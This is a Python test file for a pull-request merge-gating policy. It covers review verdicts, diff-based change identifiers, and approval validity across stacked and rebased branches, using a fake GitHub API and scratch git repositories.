"""The land skill's tests: the verdict, change_id, the workflow reader, setup's plan, and the bot's token handling, all
in-process with literal values; and the wiring that spans files and would otherwise drift."""
import base64
import contextlib
import copy
import io
import dataclasses
import datetime
import hashlib
import json
import os
import pathlib
import re
import signal
import subprocess
import sys
import tempfile
import textwrap
import time
import types
import unittest
import unittest.mock
import urllib.parse

ROOT = pathlib.Path(__file__).resolve().parents[1]
LAND_SCRIPTS = ROOT / "skills" / "shared" / "land" / "scripts"
GATEWAY_GITHUB = ROOT / "services" / "gateway" / "src" / "github.ts"

sys.path.insert(0, str(LAND_SCRIPTS))

from land_lib import commands, github, hooks, mode, model, policy, receipts, setup, siblings, steward, triggers, workflows, workspace  # noqa: E402

HEAD = "a" * 40
OLD = "b" * 40
RULES = policy.Rules(design=("app/**/*.css", "app/components/**"), content=("content/**",), reviewers=("cychien",))


def facts(**changes):
    """A bot PR that changes one backend file, with no reviews, bound to HEAD."""
    base = policy.Facts(head=HEAD, author="cychien-land[bot]", head_pushed_by="cychien-land[bot]", files=("src/api.py",),
                        labels=frozenset(), body="## Scope\n\nx", change_id="cid-1", approvals=(), changes_requested_by=frozenset(),
                        head_config_readable=True, owner="cychien")
    return dataclasses.replace(base, **changes)


def approved(commit=HEAD, change="cid-1", login="cychien"):
    return (policy.Approval(login, commit, frozenset({change}) if change else frozenset()),)


class Policy(unittest.TestCase):
    """policy.verdict over literal Facts and Rules."""

    def test_a_backend_only_change_passes_with_no_review(self):
        self.assertEqual(policy.verdict(facts(), RULES), policy.Verdict(True, ("passes: no design, content, or gate path changed",)))

    def test_a_design_or_content_path_waits_for_a_listed_reviewers_approval(self):
        for path, reason in (("app/styles/a.css", "design: app/styles/a.css"), ("content/blog/x.md", "content: content/blog/x.md")):
            self.assertEqual(policy.verdict(facts(files=(path,)), RULES),
                             policy.Verdict(False, (f"waits for cychien to approve {HEAD[:12]}", reason), wants_review=True))
        self.assertEqual(policy.verdict(facts(files=("app/styles/a.css",), approvals=approved()), RULES),
                         policy.Verdict(True, ("passes: approved by cychien",)))

    def test_an_approval_by_anyone_else_or_by_a_bot_does_not_count(self):
        for login in ("someone", "cychien-land[bot]"):
            self.assertFalse(policy.verdict(facts(files=("content/a.md",), approvals=approved(login=login)), RULES).ok)

    def test_the_owner_is_the_reviewer_when_the_config_names_none(self):
        r = dataclasses.replace(RULES, reviewers=())
        self.assertEqual(policy.verdict(facts(files=("content/a.md",), approvals=approved()), r).reasons, ("passes: approved by cychien",))

    def test_changes_requested_by_a_reviewer_holds_it_even_with_an_older_approval(self):
        f = facts(files=("content/a.md",), approvals=approved(), changes_requested_by=frozenset({"cychien"}))
        self.assertFalse(policy.verdict(f, RULES).ok)

    def test_the_bypass_label_releases_design_and_content_but_never_the_gates_own_paths(self):
        label = frozenset({policy.LABEL_NO_REVIEW})
        self.assertEqual(policy.verdict(facts(files=("app/a.css", "content/a.md"), labels=label), RULES),
                         policy.Verdict(True, ("passes: the owner waived review of this PR",)))
        for gate in (".github/land.json", ".github/workflows/ci.yml"):
            self.assertEqual(policy.verdict(facts(files=(gate,), labels=label), RULES),
                             policy.Verdict(False, (f"waits for cychien to approve {HEAD[:12]}", f"gate: {gate}"), wants_review=True))

    def test_parked_and_do_not_merge_labels_and_a_not_ready_section_fail_whatever_else_holds(self):
        ok = dict(files=("src/a.py",), approvals=approved())
        self.assertEqual(policy.verdict(facts(labels=frozenset({policy.LABEL_PARKED}), **ok), RULES).reasons,
                         ("parked: the steward gave up after two fix rounds; the owner decides",))
        failed = ("the description lists a verification check that failed or could not run",)
        self.assertEqual(policy.verdict(facts(labels=frozenset({policy.LABEL_DO_NOT_MERGE}), **ok), RULES).reasons, failed)
        self.assertEqual(policy.verdict(facts(body="## Scope\n\nx\n\n## Not ready to merge\n\n- e2e", **ok), RULES).reasons, failed)

    def test_a_missing_or_broken_base_config_fails_every_pull_request_even_an_approved_one(self):
        for text in (None, "{", '{"version": 2, "mode": "gated"}', '{"version": 1, "mode": "gated", "design": "app/**"}',
                     '{"version": 1, "mode": "gated", "typo": []}'):
            r = policy.rules(text)
            self.assertTrue(r.unreadable, text)
            self.assertEqual(policy.verdict(facts(approvals=approved(), author="cychien", head_pushed_by="cychien"), r).reasons,
                             ("the base branch's .github/land.json is missing or unreadable; no PR merges until the owner repairs it",))

    def test_a_pull_request_whose_own_config_does_not_parse_never_passes(self):
        f = facts(files=(".github/land.json",), head_config_readable=False, author="cychien", head_pushed_by="cychien")
        self.assertEqual(policy.verdict(f, RULES).reasons, ("this PR's .github/land.json is not a valid version 1 config",))

    def test_an_approval_counts_for_its_head_and_for_a_head_that_only_merged_the_base_in(self):
        on_old = approved(commit=OLD, change="cid-1")
        self.assertTrue(policy.verdict(facts(files=("content/a.md",), approvals=on_old), RULES).ok)

    def test_an_approval_of_an_older_change_does_not_count(self):
        for change in ("cid-0", None):
            self.assertFalse(policy.verdict(facts(files=("content/a.md",), approvals=approved(commit=OLD, change=change)), RULES).ok)
        self.assertFalse(policy.verdict(facts(files=("content/a.md",), change_id=None, approvals=approved(commit=OLD, change=None)), RULES).ok)


    def test_a_pull_request_the_owner_opened_and_pushed_counts_as_reviewed(self):
        f = facts(files=(".github/land.json", ".github/workflows/land-policy.yml"), author="cychien", head_pushed_by="cychien")
        self.assertEqual(policy.verdict(f, RULES),
                         policy.Verdict(True, ("passes: cychien opened this PR and pushed its head",)))

    def test_an_owners_pull_request_with_a_head_the_bot_pushed_or_a_reopen_needs_an_approval(self):
        for pusher in ("cychien-land[bot]", None):
            f = facts(files=(".github/land.json",), author="cychien", head_pushed_by=pusher)
            self.assertFalse(policy.verdict(f, RULES).ok, pusher)

    def test_double_star_crosses_folders_and_a_single_star_does_not(self):
        cases = [("app/a.css", "app/*.css", True), ("app/x/a.css", "app/*.css", False), ("app/x/a.css", "app/**/*.css", True),
                 ("app/a.css", "app/**/*.css", True), ("content/a/b/c.md", "content/**", True), ("contents/a.md", "content/**", False),
                 ("a.css", "**/*.css", True), ("x/y/a.css", "**/*.css", True), ("app/a.cs", "app/?.cs", True), ("app/ab.cs", "app/?.cs", False),
                 ("app/a+b.css", "app/a+b.css", True), (".github/workflows/ci.yml", ".github/workflows/**", True)]
        self.assertEqual([(p, g, policy.matches(p, g)) for p, g, _ in cases], cases)

    def test_review_reasons_count_a_renamed_file_under_both_names(self):
        self.assertEqual(policy.review_reasons(("content/new.md", "app/old.css"), RULES), ("design: app/old.css", "content: content/new.md"))


    def test_the_run_name_matches_the_workflows_run_name_expression(self):
        self.assertEqual(policy.run_name("pull_request_target", "opened", 5, 1478945309, HEAD),
                         f"land/pull_request_target/opened/5/1478945309/{HEAD}")
        asset = (LAND_SCRIPTS.parent / "assets" / "land-policy.yml").read_text()
        expression = re.search(r"^run-name: (.*)$", asset, re.M).group(1)
        rendered = (expression.replace("${{ github.event_name }}", "pull_request_target").replace("${{ github.event.action }}", "opened")
                    .replace("${{ github.event.pull_request.number }}", "5").replace("${{ github.event.pull_request.head.repo.id }}", "1478945309")
                    .replace("${{ github.event.pull_request.head.sha }}", HEAD))
        self.assertEqual(rendered, policy.run_name("pull_request_target", "opened", 5, 1478945309, HEAD))


DIFF = """diff --git a/design/theme.css b/design/theme.css
index 5b9cc3b..25ab402 100644
--- a/design/theme.css
+++ b/design/theme.css
@@ -1 +1,2 @@
 color: red
+/* probe */
"""


class ChangeId(unittest.TestCase):
    """The oracle digests were computed by hand with `shasum -a 256` over the documented serialization: one JSON list per
    file (header, kept meta lines, then each hunk's "@@ -a,b +c,d @@" and its lines), each followed by a newline, files in
    header order."""

    def test_the_digest_of_a_seeded_diff_is_the_hand_computed_one(self):
        self.assertEqual(policy.change_id(DIFF), "a19747f4c61d5efb14979968eac43f0a9eed09a3d16b45e77ccf34151cfaf461")
        two = ("diff --git a/b.css b/b.css\nnew file mode 100644\nindex 0000000..1111111\n--- /dev/null\n+++ b/b.css\n@@ -0,0 +1 @@\n+x {}\n"
               "diff --git a/a.md b/a.md\nindex 2222222..3333333 100644\n--- a/a.md\n+++ b/a.md\n@@ -3,3 +3,3 @@ intro\n ctx\n-old line\n+new line\n ctx\n")
        self.assertEqual(policy.change_id(two), "ad333f06534969030ce138e62f3146fa4c6eda10d226dfde59edebf1e0ce7762")

    def test_change_id_ignores_blob_ids_and_hunk_titles_of_a_base_that_moved_below_or_elsewhere(self):
        moved = DIFF.replace("index 5b9cc3b..25ab402", "index bdfb4cc..c09c72f").replace("@@ -1 +1,2 @@", "@@ -1 +1,2 @@ :root")
        self.assertEqual(policy.change_id(moved), policy.change_id(DIFF))

    def test_a_base_change_above_the_pull_requests_lines_in_the_same_file_asks_again(self):
        self.assertNotEqual(policy.change_id(DIFF.replace("@@ -1 +1,2 @@", "@@ -40 +40,2 @@")), policy.change_id(DIFF))

    def test_change_id_sees_an_edited_line_a_moved_edit_and_a_base_change_inside_the_hunk(self):
        for edited in (DIFF.replace("+/* probe */", "+/* probe! */"), DIFF.replace("+/* probe */", "+ /* probe */"),
                       DIFF + "+/* second */\n", DIFF.replace("design/theme.css", "design/other.css"),
                       DIFF.replace(" color: red\n", " /* c */\n /* d */\n color: red\n")):
            self.assertNotEqual(policy.change_id(edited), policy.change_id(DIFF))

    def test_the_same_edit_made_at_another_place_in_the_file_is_another_change(self):
        head = "diff --git a/r.md b/r.md\nindex 1..2 100644\n--- a/r.md\n+++ b/r.md\n"
        first = head + "@@ -1,3 +1,2 @@\n intro\n-foo\n bar\n"
        second = head + "@@ -9,3 +9,2 @@\n outro\n-foo\n end\n"
        self.assertNotEqual(policy.change_id(first), policy.change_id(second))
        twin = head + "@@ -9,3 +9,2 @@\n intro\n-foo\n bar\n"
        self.assertNotEqual(policy.change_id(first), policy.change_id(twin))

    def test_a_removed_line_that_starts_with_dashes_is_a_change_not_a_header(self):
        diff = "diff --git a/n.md b/n.md\nindex 1..2 100644\n--- a/n.md\n+++ b/n.md\n@@ -1,2 +1 @@\n keep\n--- rule\n"
        self.assertNotEqual(policy.change_id(diff), policy.change_id(diff.replace("--- rule\n", "")))

    def test_a_binary_file_is_known_by_its_blob_ids(self):
        diff = "diff --git a/i.png b/i.png\nindex 1111111..2222222 100644\nBinary files a/i.png and b/i.png differ\n"
        self.assertNotEqual(policy.change_id(diff), policy.change_id(diff.replace("2222222", "3333333")))
        self.assertEqual(policy.change_id(diff), policy.change_id(diff.replace("100644", "100755")))


class FakeApi(policy.Api):
    """GitHub for the runner side: answers by path from `routes`, records each call."""

    def __init__(self, routes):
        self.routes, self.calls = routes, []
        super().__init__("ghs_job", send=self.answer)

    def answer(self, method, url, accept):
        path = url[len("https://api.github.com/"):]
        self.calls.append(f"{method} {path}")
        for pattern, reply in self.routes:
            if re.fullmatch(pattern, f"{method} {path}"):
                status, body = (reply(path, accept) if reply.__code__.co_argcount == 2 else reply(path)) if callable(reply) else reply
                return status, body if isinstance(body, str) else json.dumps(body)
        return 404, '{"message": "Not Found"}'


CONFIG = json.dumps({"version": 1, "mode": "gated", "design": ["design/**"], "content": [], "checks": ["test"], "reviewers": ["cychien"]})


def runner_routes(reviews=(), files=("design/theme.css",), head=HEAD, author="cychien-land[bot]", pushes=None, elsewhere=(), fork=False):
    """GitHub for one PR from branch `f`. `pushes` is the branch's activity, newest first, as (actor, after, kind); by
    default the bot created the branch at HEAD. `elsewhere` is activity on other branches."""
    pr = {"head": {"sha": head, "ref": "f", "repo": {"full_name": "fork/r" if fork else "o/r", "id": 78 if fork else 77}},
          "base": {"ref": "main"}, "user": {"login": author}, "labels": [], "body": "## Scope\n\nx", "changed_files": len(files)}
    own = [{"actor": {"login": a}, "after": after, "activity_type": kind, "ref": "refs/heads/f"}
           for a, after, kind in (pushes if pushes is not None else [("cychien-land[bot]", HEAD, "branch_creation")])]
    others = [{"actor": {"login": a}, "after": after, "activity_type": kind, "ref": "refs/heads/g"} for a, after, kind in elsewhere]
    return [
        (r"GET repos/o/r/activity\?ref=refs%2Fheads%2Ff&per_page=100", (200, own)),
        (r"GET repos/o/r/activity\?per_page=100", (200, own + others)),
        (r"GET repos/o/r/pulls/5", (200, pr)),
        (r"GET repos/o/r/pulls/5/files\?per_page=100&page=1", (200, [{"filename": f} for f in files])),
        (r"GET repos/o/r/pulls/5/reviews\?per_page=100&page=1", (200, list(reviews))),
        (rf"GET repos/o/r/compare/main\.\.\.{HEAD}", (200, DIFF)),
        (rf"GET repos/o/r/compare/main\.\.\.{OLD}", (200, DIFF.replace("index 5b9cc3b..25ab402", "index 1111111..2222222"))),
        (r"GET repos/o/r/contents/\.github/land\.json\?ref=main", (200, CONFIG)),
        (r"GET repos/o/r/issues/5/timeline\?per_page=100&page=1", (200, [])),
    ]


PAYLOAD = {"action": "opened", "sender": {"login": "cychien-land[bot]"}, "repository": {"owner": {"login": "cychien"}, "default_branch": "main"},
           "pull_request": {"number": 5, "head": {"sha": HEAD, "repo": {"id": 77}}}}


class StackBase(unittest.TestCase):
    """Where a PR's rules come from: the default branch, through a stack's base, never a lower layer's branch."""

    def test_the_rules_come_from_the_default_branch_or_the_pr_cannot_be_judged(self):
        cases = [
            ({"base": {"ref": "main"}}, "main", ("main", None)),
            ({"base": {"ref": "land/one"}, "stack": {"base": {"ref": "main", "sha": OLD}}}, "main", ("main", None)),
            ({"base": {"ref": "land/one"}, "stack": {"base": {"ref": "dev", "sha": OLD}}}, "main",
             ("land/one", "this PR's stack is based on dev, not main; only the default branch's rules judge it")),
            ({"base": {"ref": "land/one"}}, "main",
             ("land/one", "this PR is based on land/one, not main: it waits until it is stacked on main")),
            ({"base": {"ref": "main"}}, None, ("main", "GitHub did not name the repository's default branch, so the rules cannot be read")),
        ]
        for pr, default, expected in cases:
            self.assertEqual(policy.rules_base(pr, default), expected, pr)

    def test_a_stacked_layer_is_judged_by_the_default_branchs_rules_and_an_unlinked_one_waits(self):
        def routes(pr_changes):
            rows = runner_routes(files=("design/theme.css",))
            at = next(i for i, (pattern, _) in enumerate(rows) if pattern == r"GET repos/o/r/pulls/5")
            rows[at] = (rows[at][0], (200, {**rows[at][1][1], "base": {"ref": "land/one"}, **pr_changes}))
            rows.append((r"GET repos/o/r/compare/land%2Fone\.\.\.a{40}", (200, DIFF)))
            return rows
        api = FakeApi(routes({"stack": {"base": {"ref": "main", "sha": OLD}, "number": 9, "position": 2, "size": 2}}))
        f, r = policy.read_facts(api, "o/r", 5, PAYLOAD)
        self.assertEqual((f.base_problem, r.design), (None, ("design/**",)))
        self.assertIn("GET repos/o/r/contents/.github/land.json?ref=main", api.calls)
        api = FakeApi(routes({}))
        f, r = policy.read_facts(api, "o/r", 5, PAYLOAD)
        self.assertEqual(policy.verdict(f, r), policy.Verdict(False, ("this PR is based on land/one, not main: it waits until it is stacked on main",)))
        self.assertEqual([c for c in api.calls if "contents" in c], [])


class GitHistory:
    """A scratch repository whose three-dot diffs stand in for GitHub's compare, the expected answer computed by git."""

    def __init__(self, root: pathlib.Path):
        self.root = root
        self.git("init", "-q", "-b", "main")
        self.git("config", "user.name", "Fixture")
        self.git("config", "user.email", "fixture@example.invalid")
        self.git("config", "commit.gpgsign", "false")

    def git(self, *args: str) -> str:
        return subprocess.run(["git", "-C", str(self.root), *args], check=True, capture_output=True, text=True).stdout.strip()

    def commit(self, on: str, files: dict, message: str) -> str:
        """A commit whose parent is `on` (a commit or None for a root) holding the files of `on` updated by `files`."""
        if on:
            self.git("checkout", "-q", "--detach", on)
        else:
            self.git("checkout", "-q", "--orphan", f"root-{len(files)}-{message[:3]}")
            self.git("rm", "-rq", "--cached", "--ignore-unmatch", ".")
        for name, text in files.items():
            path = self.root / name
            if text is None:
                path.unlink()
            else:
                path.write_text(text)
        self.git("add", "-A")
        self.git("commit", "-q", "--allow-empty", "-m", message)
        return self.git("rev-parse", "HEAD")

    def diff(self, base: str, head: str) -> str:
        return subprocess.run(["git", "-C", str(self.root), "diff", f"{base}...{head}"], check=True, capture_output=True, text=True).stdout


def lines(*rows: str) -> str:
    return "".join(f"{row}\n" for row in rows)


class ReviewBase(unittest.TestCase):
    """An approval covers exactly the diff GitHub showed the reviewer: the oracle is git's own three-dot diff."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.h = GitHistory(pathlib.Path(self.tmp.name))

    def judge(self, base_ref: str, refs: dict, head: str, approved_at: str, review_base, stacked=None, moves=(), head_history=None,
              move_tips=None, no_diff=False) -> policy.Verdict:
        """The verdict `read_facts` reaches on a design PR at `head` whose base ref `base_ref` points at refs[base_ref],
        approved on `approved_at` (which became the head at 10:00, the review submitted at 10:30), with the review run
        recording `review_base` (None: no record) and the base moved at the times in `moves`. A base other than main is
        a stack layer unless `stacked` says otherwise."""
        h = self.h

        def resolve(name: str) -> str:
            name = urllib.parse.unquote(name)
            return refs.get(name, name)

        def compare(path, accept):
            a, b = re.fullmatch(r"repos/o/r/compare/(.+)\.\.\.([0-9a-f]{40})", path).groups()
            if accept != "application/vnd.github.diff":
                return contains(path)
            if no_diff:
                return 406, '{"message": "diff too large"}'
            return 200, h.diff(resolve(a), b)

        def contains(path):
            a, b = re.fullmatch(r"repos/o/r/compare/(.+)\.\.\.([0-9a-f]{40})", path).groups()
            ok = subprocess.run(["git", "-C", str(h.root), "merge-base", "--is-ancestor", resolve(a), b], capture_output=True).returncode == 0
            return 200, {"status": "ahead" if ok else "diverged"}
        files = [{"filename": n} for n in h.git("diff", "--name-only", f"{refs[base_ref]}...{head}").splitlines()]
        pr = {"head": {"sha": head, "ref": "f", "repo": {"full_name": "o/r"}}, "base": {"ref": base_ref},
              "user": {"login": "cychien-land[bot]"}, "labels": [], "body": "## Scope\n\nx", "changed_files": len(files)}
        if base_ref != "main" if stacked is None else stacked:
            pr["stack"] = {"base": {"ref": "main", "sha": refs["main"]}, "number": 9, "position": 2, "size": 2}
        runs = [] if review_base is None else [{"display_title": policy.refresh_run_name("pull_request_review", "submitted", 5, 77, approved_at, review_base, "11"),
                                                "head_repository": {"full_name": "o/r"}}]
        config = json.dumps({"version": 1, "mode": "gated", "design": ["*.txt"], "content": [], "checks": [], "reviewers": ["cychien"]})
        api = FakeApi([
            (r"GET repos/o/r/pulls/5", (200, pr)),
            (r"GET repos/o/r/pulls/5/files\?per_page=100&page=1", (200, files)),
            (r"GET repos/o/r/pulls/5/reviews\?per_page=100&page=1", (200, [{"id": 11, "user": {"login": "cychien"}, "state": "APPROVED", "commit_id": approved_at,
                                                                           "submitted_at": "2026-12-02T10:30:00Z"}])),
            (r"GET repos/o/r/issues/5/timeline\?per_page=100&page=1", (200, [{"event": "base_ref_force_pushed", "created_at": t} for t in moves])),
            (r"GET repos/o/r/activity\?ref=refs%2Fheads%2Ff&per_page=100", (200, [{"after": sha, "activity_type": "push", "timestamp": t}
                                                                                   for t, sha in (head_history or [("2026-12-02T10:00:00Z", approved_at)])])),
            (rf"GET repos/o/r/activity\?ref=refs%2Fheads%2F{re.escape(urllib.parse.quote(base_ref, safe=''))}&per_page=100",
             (200, [{"after": tip, "activity_type": "force_push", "timestamp": t} for t, tip in (move_tips or {}).items()])),
            (r"GET repos/o/r/compare/.*", compare),
            (rf"GET repos/o/r/actions/workflows/land-refresh\.yml/runs\?event=pull_request_review&head_sha={approved_at}&per_page=100", (200, {"workflow_runs": runs})),
            (r"GET repos/o/r/activity\?.*", (200, [])),
            (r"GET repos/o/r/contents/\.github/land\.json\?ref=main", (200, config)),
        ])
        payload = {**PAYLOAD, "pull_request": {"number": 5, "head": {"sha": head, "repo": {"id": 77}}}}
        with unittest.mock.patch.object(policy, "POLL_S", 0):
            return policy.verdict(*policy.read_facts(api, "o/r", 5, payload))

    def test_blast_radius_counterexample_a_title_only_approval_never_covers_a_title_and_fee_head(self):
        h = self.h
        anchor = h.commit(None, {"fee.txt": "fee=0\n", "title.txt": "old\n"}, "initial")
        past = h.commit(anchor, {"title.txt": "side\n"}, "an old tip of the lower branch")
        review_base = h.commit(anchor, {"fee.txt": "fee=10\n"}, "lower raises the fee")
        approved_at = h.commit(review_base, {"title.txt": "new\n"}, "upper changes the title")
        current_base = h.commit(review_base, {"fee.txt": "fee=0\n"}, "lower resets the fee")
        head = h.commit(current_base, {"fee.txt": "fee=10\n", "title.txt": "new\n"}, "upper changes the title and the fee")
        refs = {"main": anchor, "land/one": current_base}
        self.assertEqual(policy.change_id(h.diff(past, approved_at)), policy.change_id(h.diff(current_base, head)))
        for recorded in (review_base, None):
            self.assertFalse(self.judge("land/one", refs, head, approved_at, recorded).ok, recorded)

    def test_a_layer_retargeted_after_the_layer_below_squash_merged_keeps_its_approval(self):
        h = self.h
        anchor = h.commit(None, {"a.txt": "a\n", "b.txt": "b\n"}, "initial")
        lower = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer")
        approved_at = h.commit(lower, {"b.txt": "b2\n"}, "upper layer")
        squash = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer (#1)")
        head = h.commit(squash, {"b.txt": "b2\n"}, "upper layer, rebased by GitHub")
        refs = {"main": squash}
        self.assertTrue(self.judge("main", refs, head, approved_at, lower).ok)
        self.assertFalse(self.judge("main", refs, head, approved_at, None).ok)

    def test_a_lower_fix_elsewhere_or_a_base_rewritten_twice_keeps_it_and_a_fix_in_its_context_asks_again(self):
        h = self.h
        anchor = h.commit(None, {"a.txt": "a\n", "s.txt": lines("1", "2", "3", "4", "5", "6", "7", "8")}, "initial")
        lower = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer")
        approved_at = h.commit(lower, {"s.txt": lines("1", "2", "3", "4", "five", "6", "7", "8")}, "upper layer")
        own = {"s.txt": lines("1", "2", "3", "4", "five", "6", "7", "8")}
        elsewhere = h.commit(lower, {"c.txt": "c\n"}, "lower fix in another file")
        self.assertTrue(self.judge("land/one", {"main": anchor, "land/one": elsewhere}, h.commit(elsewhere, own, "rebased"), approved_at, lower).ok)
        once = h.commit(anchor, {"a.txt": "a3\n"}, "lower rewritten")
        twice = h.commit(anchor, {"a.txt": "a4\n"}, "lower rewritten again")
        self.assertTrue(self.judge("land/one", {"main": anchor, "land/one": twice}, h.commit(twice, own, "rebased twice"), approved_at, lower).ok)
        near = h.commit(lower, {"s.txt": lines("1", "2", "3", "4", "5", "SIX", "7", "8")}, "lower fix beside the upper's line")
        rebased = h.commit(near, {"s.txt": lines("1", "2", "3", "4", "five", "SIX", "7", "8")}, "rebased onto the fix")
        self.assertFalse(self.judge("land/one", {"main": anchor, "land/one": near}, rebased, approved_at, lower).ok)
        self.assertNotEqual(once, twice)

    def test_an_approval_on_the_head_needs_no_record_and_an_edit_of_the_own_lines_asks_again(self):
        h = self.h
        root = h.commit(None, {"t.txt": "x\n"}, "first commit")
        head = h.commit(root, {"t.txt": "y\n"}, "the only change")
        self.assertTrue(self.judge("main", {"main": root}, head, head, None).ok)
        edited = h.commit(head, {"t.txt": "z\n"}, "an edit after the approval")
        self.assertFalse(self.judge("main", {"main": root}, edited, head, root).ok)

    def test_a_rewritten_lower_branch_cannot_carry_a_title_approval_to_the_fee_it_dropped(self):
        h = self.h
        anchor = h.commit(None, {"fee.txt": "fee=0\n", "title.txt": "old\n", "other.txt": "o\n"}, "initial")
        lower = h.commit(anchor, {"fee.txt": "fee=10\n"}, "lower raises the fee")
        approved_at = h.commit(lower, {"title.txt": "new\n"}, "upper changes the title")
        rewritten = h.commit(anchor, {"other.txt": "o2\n"}, "lower rewritten, the fee gone")
        head = h.commit(rewritten, {"fee.txt": "fee=10\n", "title.txt": "new\n"}, "upper carries the fee itself")
        refs = {"main": anchor, "land/one": rewritten}
        for recorded in (lower, None):
            self.assertFalse(self.judge("land/one", refs, head, approved_at, recorded).ok, recorded)
        self.assertFalse(self.judge("land/one", refs, approved_at, approved_at, lower).ok)
        self.assertFalse(self.judge("main", {"main": anchor}, approved_at, approved_at, lower, stacked=True).ok)

    def test_a_base_moved_while_the_reviewer_read_voids_the_record(self):
        h = self.h
        anchor = h.commit(None, {"a.txt": "a\n", "b.txt": "b\n"}, "initial")
        lower = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer")
        approved_at = h.commit(lower, {"b.txt": "b2\n"}, "upper layer")
        refs = {"main": anchor, "land/one": lower}
        self.assertTrue(self.judge("land/one", refs, approved_at, approved_at, lower).ok)
        self.assertTrue(self.judge("land/one", refs, approved_at, approved_at, lower, moves=("2026-12-02T09:00:00Z", "2026-12-02T11:00:00Z")).ok)
        self.assertFalse(self.judge("land/one", refs, approved_at, approved_at, lower, moves=("2026-12-02T10:15:00Z",)).ok)

    def test_a_head_pushed_away_and_back_is_judged_from_when_it_first_became_the_head(self):
        h = self.h
        anchor = h.commit(None, {"a.txt": "a\n", "b.txt": "b\n"}, "initial")
        lower = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer")
        approved_at = h.commit(lower, {"b.txt": "b2\n"}, "upper layer")
        refs = {"main": anchor, "land/one": lower}
        history = [("2026-12-02T10:10:00Z", approved_at), ("2026-12-02T10:06:00Z", "e" * 40), ("2026-12-02T10:00:00Z", approved_at)]
        self.assertFalse(self.judge("land/one", refs, approved_at, approved_at, lower, moves=("2026-12-02T10:05:00Z",), head_history=history).ok)

    def test_a_rebase_that_came_before_the_reviewed_head_does_not_void_its_record(self):
        h = self.h
        anchor = h.commit(None, {"a.txt": "a\n", "b.txt": "b\n"}, "initial")
        lower = h.commit(anchor, {"a.txt": "a2\n"}, "lower layer, rebased")
        approved_at = h.commit(lower, {"b.txt": "b2\n"}, "upper layer, rebased onto it")
        refs = {"main": anchor, "land/one": lower}
        verdict = self.judge("land/one", refs, approved_at, approved_at, lower, moves=("2026-12-02T10:00:00Z",), move_tips={"2026-12-02T10:00:00Z": lower})
        self.assertTrue(verdict.ok, verdict)
        voided = self.judge("land/one", refs, approved_at, approved_at, lower, moves=("2026-12-02T10:15:00Z",), move_tips={"2026-12-02T10:15:00Z": "f" * 40})
        self.assertEqual(voided.reasons[:2], (f"waits for cychien to approve {approved_at[:12]}",
                                              f"cychien's approval of {approved_at[:12]} does not count: its base was rewritten while it was "
                                              "under review (2026-12-02T10:15:00Z); a new head can be approved"))

    def test_a_pr_unstacked_onto_the_default_branch_keeps_no_same_head_approval_from_its_stacked_life(self):
        h = self.h
        anchor = h.commit(None, {"fee.txt": "fee=0\n", "title.txt": "old\n"}, "initial")
        lower = h.commit(anchor, {"fee.txt": "fee=10\n"}, "lower raises the fee")
        approved_at = h.commit(lower, {"title.txt": "new\n"}, "upper changes the title")
        retargeted = ("2026-12-02T10:40:00Z",)
        self.assertFalse(self.judge("main", {"main": anchor}, approved_at, approved_at, None, stacked=False, moves=retargeted).ok)
        self.assertFalse(self.judge("main", {"main": anchor}, approved_at, approved_at, lower, stacked=False, moves=("2026-12-02T10:15:00Z",)).ok)

    def test_on_the_default_branch_an_approval_of_the_head_counts_even_when_github_gives_no_diff(self):
        h = self.h
        root = h.commit(None, {"t.txt": "x\n"}, "first commit")
        head = h.commit(root, {"t.txt": "y\n"}, "the change")
        self.assertTrue(self.judge("main", {"main": root}, head, head, root, no_diff=True).ok)

    def test_on_the_default_branch_an_approval_without_a_record_counts_as_before(self):
        h = self.h
        root = h.commit(None, {"t.txt": "x\n", "u.txt": "u\n"}, "first commit")
        approved_at = h.commit(root, {"t.txt": "y\n"}, "the change")
        later = h.commit(root, {"u.txt": "u2\n"}, "main moves on")
        merged = h.commit(later, {"t.txt": "y\n"}, "the change on the new main")
        self.assertTrue(self.judge("main", {"main": later}, merged, approved_at, None).ok)
        self.assertTrue(self.judge("main", {"main": root}, approved_at, approved_at, None).ok)

    def test_the_record_is_read_only_from_this_prs_run_for_this_review_and_commit(self):
        base = "d" * 40
        good = policy.refresh_run_name("pull_request_review", "submitted", 5, 77, OLD, base, "11")
        cases = [
            ([good], base),
            ([policy.refresh_run_name("pull_request_review", "submitted", 6, 77, OLD, base, "11")], None),
            ([policy.refresh_run_name("pull_request_review", "submitted", 5, 77, OLD, base, "12")], None),
            ([policy.refresh_run_name("pull_request_review", "submitted", 5, 77, HEAD, base, "11")], None),
            ([policy.refresh_run_name("pull_request_target", "edited", 5, 77, OLD, base, "11")], None),
            ([policy.refresh_run_name("pull_request_review", "submitted", 5, 77, OLD, "main", "11")], None),
            ([policy.run_name("pull_request_review", "submitted", 5, 77, OLD)], None),
        ]
        for titles, expected in cases:
            api = FakeApi([(r"GET repos/o/r/actions/workflows/land-refresh\.yml/runs\?.*", (200, {"workflow_runs": [{"display_title": t, "head_repository": {"full_name": "o/r"}} for t in titles]}))])
            self.assertEqual(api.review_base("o/r", 5, 11, OLD), expected, titles)
        api = FakeApi([(r"GET repos/o/r/actions/workflows/land-refresh\.yml/runs\?.*", (403, '{"message": "Resource not accessible by integration"}'))])
        self.assertIsNone(api.review_base("o/r", 5, 11, OLD))
        forked = FakeApi([(r"GET repos/o/r/actions/workflows/land-refresh\.yml/runs\?.*",
                           (200, {"workflow_runs": [{"display_title": good, "head_repository": {"full_name": "someone/r"}}]}))])
        self.assertIsNone(forked.review_base("o/r", 5, 11, OLD))

    def test_the_refresh_run_name_matches_the_workflows_expression(self):
        asset = (LAND_SCRIPTS.parent / "assets" / "land-refresh.yml").read_text()
        expression = re.search(r"^run-name: (.*)$", asset, re.M).group(1)
        rendered = (expression.replace("${{ github.event_name }}", "pull_request_review").replace("${{ github.event.action }}", "submitted")
                    .replace("${{ github.event.pull_request.number }}", "5").replace("${{ github.event.pull_request.head.repo.id }}", "77")
                    .replace("${{ github.event.pull_request.head.sha }}", HEAD).replace("${{ github.event.pull_request.base.sha }}", OLD)
                    .replace("${{ github.event.review.id }}", "11"))
        self.assertEqual(rendered, policy.refresh_run_name("pull_request_review", "submitted", 5, 77, HEAD, OLD, "11"))


class Runner(unittest.TestCase):
